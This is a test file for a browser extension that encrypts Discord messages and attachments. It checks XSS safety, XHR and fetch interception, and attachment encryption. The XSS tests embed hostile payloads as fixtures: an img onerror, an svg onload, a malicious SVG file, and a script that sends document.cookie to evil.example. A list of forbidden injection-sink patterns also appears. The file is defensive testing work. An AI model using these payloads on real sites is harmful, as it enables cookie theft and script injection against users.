'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const vm = require('node:vm');
const { SHARED_ENCRYPTION_KEY, SHARED_KEY_BUFFER, decryptAttachment, decryptToken, encryptEnvelope, extractTokens } = require('../bridge/crypto');
const extBg = require('../extension/background');

const EXT_DIR = path.resolve(__dirname, '..', 'extension');
const GUILD_ID = '123456789012345678';

test('static XSS audit: extension contains zero HTML/script injection sinks', () => {
  const files = ['background.js', 'content.js', 'page-encrypt.js', 'popup.js', 'popup.html'];
  const forbiddenPatterns = [
    /\binnerHTML\b/,
    /\bouterHTML\b/,
    /\binsertAdjacentHTML\b/,
    /\bdocument\.write\b/,
    /\beval\s*\(/,
    /\bnew\s+Function\b/,
    /\bjavascript:/i,
    /\bsetTimeout\s*\(\s*['"`]/,
    /\bsetInterval\s*\(\s*['"`]/,
    /\bsrcdoc\b/i,
  ];

  for (const file of files) {
    const src = fs.readFileSync(path.join(EXT_DIR, file), 'utf8');
    for (const pattern of forbiddenPatterns) {
      assert.doesNotMatch(src, pattern, `${file} matched forbidden XSS sink ${pattern}`);
    }
  }

  const popupHtml = fs.readFileSync(path.join(EXT_DIR, 'popup.html'), 'utf8');
  assert.doesNotMatch(popupHtml, /\son[a-z]+\s*=/i, 'popup.html must not contain inline event handlers');
  assert.doesNotMatch(popupHtml, /<script(?![^>]*\bsrc="popup\.js")[^>]*>/i, 'popup.html must not contain inline scripts');
});

class StrictFakeElement {
  constructor(tagName) {
    const lowered = String(tagName).toLowerCase();
    if (['script', 'iframe', 'object', 'embed'].includes(lowered)) {
      throw new Error(`XSS guard: forbidden element <${lowered}> created`);
    }
    this.tagName = lowered.toUpperCase();
    this.children = [];
    this.attributes = new Map();
    this.parentElement = null;
    this._textContent = '';
    this._src = '';
    this._href = '';
    this.className = '';
    this.style = {};
    this.hidden = false;
    this.disabled = false;
    this.type = '';
    this.value = '';
    this.placeholder = '';
    this.maxLength = 0;
    this.controls = false;
    this.playsInline = false;
    this.alt = '';
    this.download = '';
    this.isConnected = true;
    this._shadow = null;
    this._classes = new Set();
    this.classList = {
      add: (...cls) => cls.forEach((c) => this._classes.add(c)),
      remove: (...cls) => cls.forEach((c) => this._classes.delete(c)),
      contains: (c) => this._classes.has(c),
      toggle: (c, force) => {
        if (force === undefined) {
          if (this._classes.has(c)) this._classes.delete(c);
          else this._classes.add(c);
        } else if (force) {
          this._classes.add(c);
        } else {
          this._classes.delete(c);
        }
      },
    };
  }

  get src() {
    return this._src;
  }
  set src(val) {
    const s = String(val);
    if (!s.startsWith('blob:')) {
      throw new Error(`XSS guard: non-blob src forbidden (${s})`);
    }
    this._src = s;
  }

  get href() {
    return this._href;
  }
  set href(val) {
    const s = String(val);
    if (!s.startsWith('blob:')) {
      throw new Error(`XSS guard: non-blob href forbidden (${s})`);
    }
    this._href = s;
  }

  get innerHTML() {
    throw new Error('XSS guard: innerHTML read forbidden');
  }
  set innerHTML(_) {
    throw new Error('XSS guard: innerHTML write forbidden');
  }
  get outerHTML() {
    throw new Error('XSS guard: outerHTML read forbidden');
  }
  set outerHTML(_) {
    throw new Error('XSS guard: outerHTML write forbidden');
  }
  insertAdjacentHTML() {
    throw new Error('XSS guard: insertAdjacentHTML forbidden');
  }

  get textContent() {
    if (this.children.length === 0) return this._textContent;
    return this.children.map((c) => c.textContent).join('');
  }
  set textContent(val) {
    this._textContent = String(val);
    this.children = [];
  }

  setAttribute(name, value) {
    if (/^on/i.test(name)) {
      throw new Error(`XSS guard: event attribute ${name} forbidden`);
    }
    if (/^(href|src)$/i.test(name) && /^\s*javascript:/i.test(String(value))) {
      throw new Error(`XSS guard: javascript: URL in ${name} forbidden`);
    }
    this.attributes.set(name, String(value));
  }

  getAttribute(name) {
    return this.attributes.has(name) ? this.attributes.get(name) : null;
  }

  appendChild(child) {
    child.parentElement = this;
    this.children.push(child);
    return child;
  }

  insertAdjacentElement(pos, elem) {
    if (pos !== 'afterend' || !this.parentElement) return;
    const idx = this.parentElement.children.indexOf(this);
    elem.parentElement = this.parentElement;
    this.parentElement.children.splice(idx + 1, 0, elem);
  }

  get nextElementSibling() {
    if (!this.parentElement) return null;
    const idx = this.parentElement.children.indexOf(this);
    return this.parentElement.children[idx + 1] || null;
  }

  get previousElementSibling() {
    if (!this.parentElement) return null;
    const idx = this.parentElement.children.indexOf(this);
    return idx > 0 ? this.parentElement.children[idx - 1] : null;
  }

  remove() {
    if (!this.parentElement) return;
    const idx = this.parentElement.children.indexOf(this);
    if (idx >= 0) this.parentElement.children.splice(idx, 1);
    this.parentElement = null;
    this.isConnected = false;
  }

  attachShadow(opts) {
    assert.equal(opts.mode, 'closed', 'Shadow DOM must be closed to isolate decrypted UI');
    this._shadow = new StrictFakeElement('shadow-root');
    return this._shadow;
  }

  addEventListener() {}
  focus() {}
}

test('dynamic XSS test: hostile Signal payloads render strictly as inert textContent inside closed Shadow DOM', async () => {
  const keyBuf = SHARED_KEY_BUFFER;
  const webKey = await extBg.importAesKey(SHARED_ENCRYPTION_KEY);

  const xssSender = 'Alice <img src=x onerror=alert(1)>';
  const xssQuote = '"><svg/onload=alert(2)>';
  const xssBody = '<script>fetch("https://evil.example/?c="+document.cookie)</script> javascript:alert(3)';

  const envelope = encryptEnvelope(
    {
      v: 1,
      d: 's2d',
      s: xssSender,
      t: 1734316322000,
      b: xssBody,
      q: { s: 'Bob <script>', b: xssQuote },
    },
    keyBuf,
    GUILD_ID
  );

  const root = new StrictFakeElement('html');
  const head = new StrictFakeElement('head');
  const body = new StrictFakeElement('body');
  const messageWrapper = new StrictFakeElement('div');
  const messageContent = new StrictFakeElement('div');
  messageContent.id = 'message-content-999';
  messageContent.setAttribute('id', 'message-content-999');
  messageContent.textContent = envelope;
  messageWrapper.appendChild(messageContent);
  body.appendChild(messageWrapper);
  root.appendChild(head);
  root.appendChild(body);

  const fakeDocument = {
    documentElement: root,
    head,
    body,
    createElement: (tag) => new StrictFakeElement(tag),
    createElementNS: (_ns, tag) => new StrictFakeElement(tag),
    getElementById: (id) => head.children.find((c) => c.id === id) || null,
    querySelector: () => null,
    querySelectorAll: (sel) => {
      if (sel === '[id^="message-content-"]') return [messageContent];
      if (sel === 'div[data-sb-card="1"]') {
        return messageWrapper.children.filter((c) => c.getAttribute('data-sb-card') === '1');
      }
      if (sel === '.sb-cipher-target') {
        return messageContent.classList.contains('sb-cipher-target') ? [messageContent] : [];
      }
      return [];
    },
    write() {
      throw new Error('XSS guard: document.write forbidden');
    },
  };

  const sandbox = {
    document: fakeDocument,
    location: { pathname: `/channels/${GUILD_ID}/555555555555555555` },
    window: { addEventListener() {} },
    requestAnimationFrame: (fn) => setTimeout(fn, 0),
    MutationObserver: class {
      observe() {}
      disconnect() {}
    },
    browser: {
      runtime: {
        onMessage: { addListener() {} },
        sendMessage: async (msg) => {
          if (msg.type === 'get-public-state') {
            return { guildId: GUILD_ID, enabled: true, configured: true };
          }
          if (msg.type === 'decrypt') {
            const payload = await extBg.decryptTokenWithKey(msg.token, msg.guildId, webKey);
            return { ok: true, payload };
          }
          return null;
        },
      },
    },
  };

  const contentSrc = fs.readFileSync(path.join(EXT_DIR, 'content.js'), 'utf8');
  vm.runInNewContext(contentSrc, sandbox);
  await new Promise((r) => setTimeout(r, 40));

  assert.equal(messageContent.classList.contains('sb-cipher-hidden'), true);
  const cardHost = messageContent.nextElementSibling;
  assert.ok(cardHost, 'Decrypted card host must be inserted after ciphertext node');
  assert.equal(cardHost.getAttribute('data-sb-card'), '1');
  assert.ok(cardHost._shadow, 'Card must use closed Shadow DOM');

  const renderedText = cardHost._shadow.textContent;
  assert.ok(renderedText.includes(xssSender), 'Sender payload rendered literally as text');
  assert.ok(renderedText.includes(xssQuote), 'Quote payload rendered literally as text');
  assert.ok(renderedText.includes(xssBody), 'Body payload rendered literally as text');
});

test('dynamic XSS test: SVG attachment (image/svg+xml) never renders inline <img> and offers inert download only', async () => {
  const keyBuf = SHARED_KEY_BUFFER;
  const webKey = await extBg.importAesKey(SHARED_ENCRYPTION_KEY);

  const svgBytes = new TextEncoder().encode('<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>');
  const envelope = encryptEnvelope(
    {
      v: 1,
      d: 's2d',
      s: 'Mallory',
      t: 1734316322000,
      b: 'look at this',
      a: [{ f: 'att-0.sb1', n: 'evil<script>.svg', m: 'image/svg+xml', z: svgBytes.length }],
    },
    keyBuf,
    GUILD_ID
  );

  const root = new StrictFakeElement('html');
  const head = new StrictFakeElement('head');
  const body = new StrictFakeElement('body');
  const messageWrapper = new StrictFakeElement('li');
  messageWrapper.id = 'chat-messages-1';
  const messageContent = new StrictFakeElement('div');
  messageContent.id = 'message-content-999';
  messageContent.setAttribute('id', 'message-content-999');
  messageContent.textContent = envelope;
  const attLink = new StrictFakeElement('a');
  attLink.setAttribute('href', 'https://cdn.discordapp.com/attachments/1/2/att-0.sb1');
  messageWrapper.appendChild(messageContent);
  messageWrapper.appendChild(attLink);
  body.appendChild(messageWrapper);
  root.appendChild(head);
  root.appendChild(body);

  const fakeDocument = {
    documentElement: root,
    head,
    body,
    createElement: (tag) => new StrictFakeElement(tag),
    createElementNS: (_ns, tag) => new StrictFakeElement(tag),
    getElementById: (id) => head.children.find((c) => c.id === id) || null,
    querySelector: () => null,
    querySelectorAll: (sel) => {
      if (sel === '[id^="message-content-"]') return [messageContent];
      if (sel === 'div[data-sb-card="1"]') {
        return messageWrapper.children.filter((c) => c.getAttribute('data-sb-card') === '1');
      }
      if (sel === '.sb-cipher-target') {
        return messageContent.classList.contains('sb-cipher-target') ? [messageContent] : [];
      }
      return [];
    },
    write() {
      throw new Error('XSS guard: document.write forbidden');
    },
  };
  messageWrapper.querySelectorAll = (sel) => (sel === 'a[href]' ? [attLink] : []);
  body.querySelectorAll = (sel) => (sel === 'a[href]' ? [attLink] : []);

  const createdBlobs = [];
  const sandbox = {
    document: fakeDocument,
    location: { pathname: `/channels/${GUILD_ID}/555555555555555555` },
    window: { addEventListener() {} },
    Blob: class {
      constructor(parts, opts) {
        this.parts = parts;
        this.type = opts?.type;
        createdBlobs.push(this);
      }
    },
    URL: class extends URL {
      static createObjectURL() {
        return 'blob:https://discord.com/safe-id';
      }
      static revokeObjectURL() {}
    },
    atob: (s) => Buffer.from(s, 'base64').toString('binary'),
    requestAnimationFrame: (fn) => setTimeout(fn, 0),
    MutationObserver: class {
      observe() {}
      disconnect() {}
    },
    browser: {
      runtime: {
        onMessage: { addListener() {} },
        sendMessage: async (msg) => {
          if (msg.type === 'get-public-state') {
            return { guildId: GUILD_ID, enabled: true, configured: true };
          }
          if (msg.type === 'decrypt') {
            const payload = await extBg.decryptTokenWithKey(msg.token, msg.guildId, webKey);
            return { ok: true, payload };
          }
          if (msg.type === 'decrypt-attachment') {
            return { ok: true, b64: Buffer.from(svgBytes).toString('base64') };
          }
          return null;
        },
      },
    },
  };

  const contentSrc = fs.readFileSync(path.join(EXT_DIR, 'content.js'), 'utf8');
  vm.runInNewContext(contentSrc, sandbox);
  await new Promise((r) => setTimeout(r, 50));

  const cardHost = messageContent.nextElementSibling;
  assert.ok(cardHost && cardHost._shadow);
  function collectTags(node, out = []) {
    out.push(node.tagName);
    for (const c of node.children || []) collectTags(c, out);
    return out;
  }
  const tags = collectTags(cardHost._shadow);
  assert.equal(tags.includes('IMG'), false, 'SVG must NEVER render inline as <img>');
  assert.equal(createdBlobs.length, 0, 'No inline blob created until user explicitly clicks Download');
  assert.ok(cardHost._shadow.textContent.includes('evil<script>.svg'));
  assert.ok(cardHost._shadow.textContent.includes('Download'));
  assert.equal(
    body.children.some((c) => c.getAttribute('data-sb-composer') === '1'),
    false,
    'Floating bottom-right composer must not exist'
  );
});

test('page-encrypt.js MAIN-world interceptor encrypts Discord XHR/fetch sends when enabled and passes plaintext when disabled', async () => {
  const { webcrypto } = require('node:crypto');
  const TARGET_GUILD = '1582586164928319538';
  const OTHER_GUILD = '999999999999999999';
  const CHANNEL_ID = '1582586165817770046';

  function setupPageSandbox(pathname) {
    const xhrCalls = [];
    const fetchCalls = [];
    const msgListeners = [];

    class FakeXHR {
      open(method, url) {
        this._m = method;
        this._u = url;
      }
      send(body) {
        xhrCalls.push({ method: this._m, url: this._u, body });
      }
    }

    const fakeWindow = {
      addEventListener(type, fn) {
        if (type === 'message') msgListeners.push(fn);
      },
      postMessage() {},
      fetch: async (input, init) => {
        fetchCalls.push({ input, init });
        return { ok: true, status: 200 };
      },
    };

    const sandbox = {
      XMLHttpRequest: FakeXHR,
      window: fakeWindow,
      location: { origin: 'https://discord.com', pathname },
      URL,
      crypto: webcrypto,
      TextEncoder,
      btoa: (s) => Buffer.from(s, 'binary').toString('base64'),
      atob: (s) => Buffer.from(s, 'base64').toString('binary'),
    };
    sandbox.fetch = fakeWindow.fetch;

    const src = fs.readFileSync(path.join(EXT_DIR, 'page-encrypt.js'), 'utf8');
    vm.runInNewContext(src, sandbox);

    function setConfig(enabled, guildId) {
      for (const fn of msgListeners) {
        fn({
          source: fakeWindow,
          origin: 'https://discord.com',
          data: { __sbConfig: true, enabled, guildId },
        });
      }
    }

    return { sandbox, xhrCalls, fetchCalls, setConfig };
  }

  // 1. Enabled on configured guild -> XHR and fetch encrypt message content
  const active = setupPageSandbox(`/channels/${TARGET_GUILD}/${CHANNEL_ID}`);
  active.setConfig(true, TARGET_GUILD);

  const xhr = new active.sandbox.XMLHttpRequest();
  xhr.open('POST', `/api/v9/channels/${CHANNEL_ID}/messages`);
  xhr.send(JSON.stringify({ content: 'hello via xhr', flags: 0 }));
  await new Promise((r) => setTimeout(r, 30));

  assert.equal(active.xhrCalls.length, 1);
  const xhrBody = JSON.parse(active.xhrCalls[0].body);
  assert.ok(xhrBody.content.startsWith('`[SB1:') && xhrBody.content.endsWith(']`'));
  const [xhrToken] = extractTokens(xhrBody.content);
  assert.equal(decryptToken(xhrToken, SHARED_KEY_BUFFER, TARGET_GUILD).b, 'hello via xhr');

  await active.sandbox.window.fetch(`https://discord.com/api/v9/channels/${CHANNEL_ID}/messages`, {
    method: 'POST',
    body: JSON.stringify({ content: 'hello via fetch' }),
  });
  assert.equal(active.fetchCalls.length, 1);
  const fetchBody = JSON.parse(active.fetchCalls[0].init.body);
  assert.ok(fetchBody.content.startsWith('`[SB1:') && fetchBody.content.endsWith(']`'));
  const [fetchToken] = extractTokens(fetchBody.content);
  assert.equal(decryptToken(fetchToken, SHARED_KEY_BUFFER, TARGET_GUILD).b, 'hello via fetch');

  // Non-message endpoints pass through untouched
  const typingXhr = new active.sandbox.XMLHttpRequest();
  typingXhr.open('POST', `/api/v9/channels/${CHANNEL_ID}/typing`);
  typingXhr.send(JSON.stringify({ content: 'not a message' }));
  assert.equal(JSON.parse(active.xhrCalls[1].body).content, 'not a message');

  // 2. Disabled / Paused -> both XHR and fetch pass plaintext untouched
  active.setConfig(false, TARGET_GUILD);
  const pausedXhr = new active.sandbox.XMLHttpRequest();
  pausedXhr.open('POST', `/api/v9/channels/${CHANNEL_ID}/messages`);
  pausedXhr.send(JSON.stringify({ content: 'plain when paused' }));
  await active.sandbox.window.fetch(`/api/v9/channels/${CHANNEL_ID}/messages`, {
    method: 'POST',
    body: JSON.stringify({ content: 'plain fetch when paused' }),
  });
  assert.equal(JSON.parse(active.xhrCalls[2].body).content, 'plain when paused');
  assert.equal(JSON.parse(active.fetchCalls[1].init.body).content, 'plain fetch when paused');

  // 3. Different Discord guild -> passes plaintext untouched even when enabled
  const other = setupPageSandbox(`/channels/${OTHER_GUILD}/${CHANNEL_ID}`);
  other.setConfig(true, TARGET_GUILD);
  const otherXhr = new other.sandbox.XMLHttpRequest();
  otherXhr.open('POST', `/api/v9/channels/${CHANNEL_ID}/messages`);
  otherXhr.send(JSON.stringify({ content: 'different server' }));
  assert.equal(JSON.parse(other.xhrCalls[0].body).content, 'different server');
});

test('page-encrypt.js encrypts 3-step native Discord Cloud Attachment uploads (POST /attachments -> PUT -> POST /messages)', async () => {
  const { webcrypto } = require('node:crypto');
  const TARGET_GUILD = '1582586164928319538';
  const CHANNEL_ID = '1582586165817770046';
  const UPLOAD_URL = 'https://discord-attachments-uploads-prd.storage.googleapis.com/signed-slot';
  const UPLOADED_FILENAME = 'uuid/att-0.sb1';

  const xhrCalls = [];
  const msgListeners = [];

  class FakeBlob {
    constructor(parts, opts = {}) {
      this._buf = Buffer.concat(
        parts.map((p) =>
          Buffer.isBuffer(p)
            ? p
            : ArrayBuffer.isView(p)
              ? Buffer.from(p.buffer, p.byteOffset, p.byteLength)
              : Buffer.from(String(p))
        )
      );
      this.size = this._buf.length;
      this.type = opts.type || '';
    }
    async arrayBuffer() {
      return this._buf.buffer.slice(this._buf.byteOffset, this._buf.byteOffset + this._buf.byteLength);
    }
  }

  class FakeXHR {
    constructor() {
      this._loadHandlers = [];
      this.status = 0;
      this.responseText = '';
    }
    open(method, url) {
      this._m = method;
      this._u = url;
    }
    addEventListener(type, fn) {
      if (type === 'load') this._loadHandlers.push(fn);
    }
    send(body) {
      xhrCalls.push({ method: this._m, url: this._u, body });
      if (this._u.endsWith('/attachments')) {
        this.status = 200;
        this.responseText = JSON.stringify({
          attachments: [{ id: 0, upload_url: UPLOAD_URL, upload_filename: UPLOADED_FILENAME }],
        });
        for (const fn of this._loadHandlers) fn();
      }
    }
  }

  const fakeWindow = {
    addEventListener(type, fn) {
      if (type === 'message') msgListeners.push(fn);
    },
    postMessage() {},
    fetch: async () => ({ ok: true, status: 200 }),
  };

  const sandbox = {
    XMLHttpRequest: FakeXHR,
    Blob: FakeBlob,
    window: fakeWindow,
    location: { origin: 'https://discord.com', pathname: `/channels/${TARGET_GUILD}/${CHANNEL_ID}` },
    URL,
    crypto: webcrypto,
    TextEncoder,
    btoa: (s) => Buffer.from(s, 'binary').toString('base64'),
    atob: (s) => Buffer.from(s, 'base64').toString('binary'),
  };
  sandbox.fetch = fakeWindow.fetch;

  const src = fs.readFileSync(path.join(EXT_DIR, 'page-encrypt.js'), 'utf8');
  vm.runInNewContext(src, sandbox);
  for (const fn of msgListeners) {
    fn({
      source: fakeWindow,
      origin: 'https://discord.com',
      data: { __sbConfig: true, enabled: true, guildId: TARGET_GUILD },
    });
  }

  // Step 1: POST /attachments
  const rawCat = Buffer.from('fake-png-cat-image-bytes');
  const initXhr = new sandbox.XMLHttpRequest();
  initXhr.open('POST', `/api/v9/channels/${CHANNEL_ID}/attachments`);
  initXhr.send(JSON.stringify({ files: [{ id: '0', filename: 'cat.png', file_size: rawCat.length }] }));
  const initSent = JSON.parse(xhrCalls[0].body);
  assert.equal(initSent.files[0].filename, 'att-0.sb1');
  assert.equal(initSent.files[0].file_size, rawCat.length + 32);

  // Step 2: PUT upload_url
  const putXhr = new sandbox.XMLHttpRequest();
  putXhr.open('PUT', UPLOAD_URL);
  putXhr.send(new FakeBlob([rawCat], { type: 'image/png' }));
  await new Promise((r) => setTimeout(r, 30));
  assert.equal(xhrCalls.length, 2);
  const uploadedBlob = xhrCalls[1].body;
  assert.equal(uploadedBlob.size, rawCat.length + 32);
  assert.deepEqual(decryptAttachment(uploadedBlob._buf, SHARED_KEY_BUFFER, TARGET_GUILD), rawCat);

  // Step 3: POST /messages with caption ''
  const msgXhr = new sandbox.XMLHttpRequest();
  msgXhr.open('POST', `/api/v9/channels/${CHANNEL_ID}/messages`);
  msgXhr.send(
    JSON.stringify({
      content: '',
      attachments: [{ id: '0', filename: 'cat.png', uploaded_filename: UPLOADED_FILENAME }],
    })
  );
  await new Promise((r) => setTimeout(r, 30));
  assert.equal(xhrCalls.length, 3);
  const msgBody = JSON.parse(xhrCalls[2].body);
  assert.equal(msgBody.attachments[0].filename, 'att-0.sb1');
  assert.ok(msgBody.content.startsWith('`[SB1:') && msgBody.content.endsWith(']`'));
  const [token] = extractTokens(msgBody.content);
  const dec = decryptToken(token, SHARED_KEY_BUFFER, TARGET_GUILD);
  assert.equal(dec.b, '');
  assert.equal(dec.a.length, 1);
  assert.equal(dec.a[0].f, 'att-0.sb1');
  assert.equal(dec.a[0].n, 'cat.png');
  assert.equal(dec.a[0].m, 'image/png');
  assert.equal(dec.a[0].z, rawCat.length);
});

test('content.js recovers underscores when Discord italicizes legacy bare [SB1:...] tokens into <em>', async () => {
  const webKey = await extBg.importAesKey(SHARED_ENCRYPTION_KEY);
  let envelopeWithUnderscores = '';
  for (let i = 0; i < 200; i += 1) {
    const candidate = encryptEnvelope(
      { v: 1, d: 'd2s', s: '', t: 1734316322000, b: `test-${i}` },
      SHARED_KEY_BUFFER,
      GUILD_ID
    );
    const bare = candidate.slice(1, -1); // strip backticks to simulate legacy bare message
    if (/^[^_]*_[^_]+_[^_]*$/.test(bare)) {
      envelopeWithUnderscores = bare;
      break;
    }
  }
  assert.ok(envelopeWithUnderscores, 'Generated bare envelope with two underscores');

  const first = envelopeWithUnderscores.indexOf('_');
  const second = envelopeWithUnderscores.indexOf('_', first + 1);
  const before = envelopeWithUnderscores.slice(0, first);
  const middle = envelopeWithUnderscores.slice(first + 1, second);
  const after = envelopeWithUnderscores.slice(second + 1);

  const root = new StrictFakeElement('html');
  const head = new StrictFakeElement('head');
  const body = new StrictFakeElement('body');
  const wrapper = new StrictFakeElement('div');
  const msgNode = new StrictFakeElement('div');
  msgNode.id = 'message-content-1';
  msgNode.setAttribute('id', 'message-content-1');
  // Simulate Discord splitting `_middle_` into <em>middle</em> (stripped underscores in textContent)
  const t1 = { nodeType: 3, nodeValue: before, textContent: before };
  const em = new StrictFakeElement('em');
  em.appendChild({ nodeType: 3, nodeValue: middle, textContent: middle });
  const t2 = { nodeType: 3, nodeValue: after, textContent: after };
  msgNode.childNodes = [t1, em, t2];
  msgNode._textContent = before + middle + after;
  msgNode.children = [em];
  Object.defineProperty(msgNode, 'textContent', {
    get() {
      return before + middle + after;
    },
  });

  wrapper.appendChild(msgNode);
  body.appendChild(wrapper);
  root.appendChild(head);
  root.appendChild(body);

  const sandbox = {
    document: {
      documentElement: root,
      head,
      body,
      createElement: (tag) => new StrictFakeElement(tag),
      createElementNS: (_ns, tag) => new StrictFakeElement(tag),
      getElementById: (id) => head.children.find((c) => c.id === id) || null,
      querySelector: () => null,
      querySelectorAll: (sel) => (sel === '[id^="message-content-"]' ? [msgNode] : []),
    },
    location: { pathname: `/channels/${GUILD_ID}/555555555555555555` },
    window: { addEventListener() {} },
    requestAnimationFrame: (fn) => setTimeout(fn, 0),
    MutationObserver: class {
      observe() {}
      disconnect() {}
    },
    browser: {
      runtime: {
        onMessage: { addListener() {} },
        sendMessage: async (msg) => {
          if (msg.type === 'get-public-state') {
            return { guildId: GUILD_ID, enabled: true, configured: true };
          }
          if (msg.type === 'decrypt') {
            const payload = await extBg.decryptTokenWithKey(msg.token, msg.guildId, webKey);
            return { ok: true, payload };
          }
          return null;
        },
      },
    },
  };

  const src = fs.readFileSync(path.join(EXT_DIR, 'content.js'), 'utf8');
  vm.runInNewContext(src, sandbox);
  await new Promise((r) => setTimeout(r, 40));

  const cardHost = msgNode.nextElementSibling;
  assert.ok(cardHost && cardHost._shadow, 'Legacy italicized token must still decrypt and render');
  assert.ok(cardHost._shadow.textContent.includes('test-'));
});
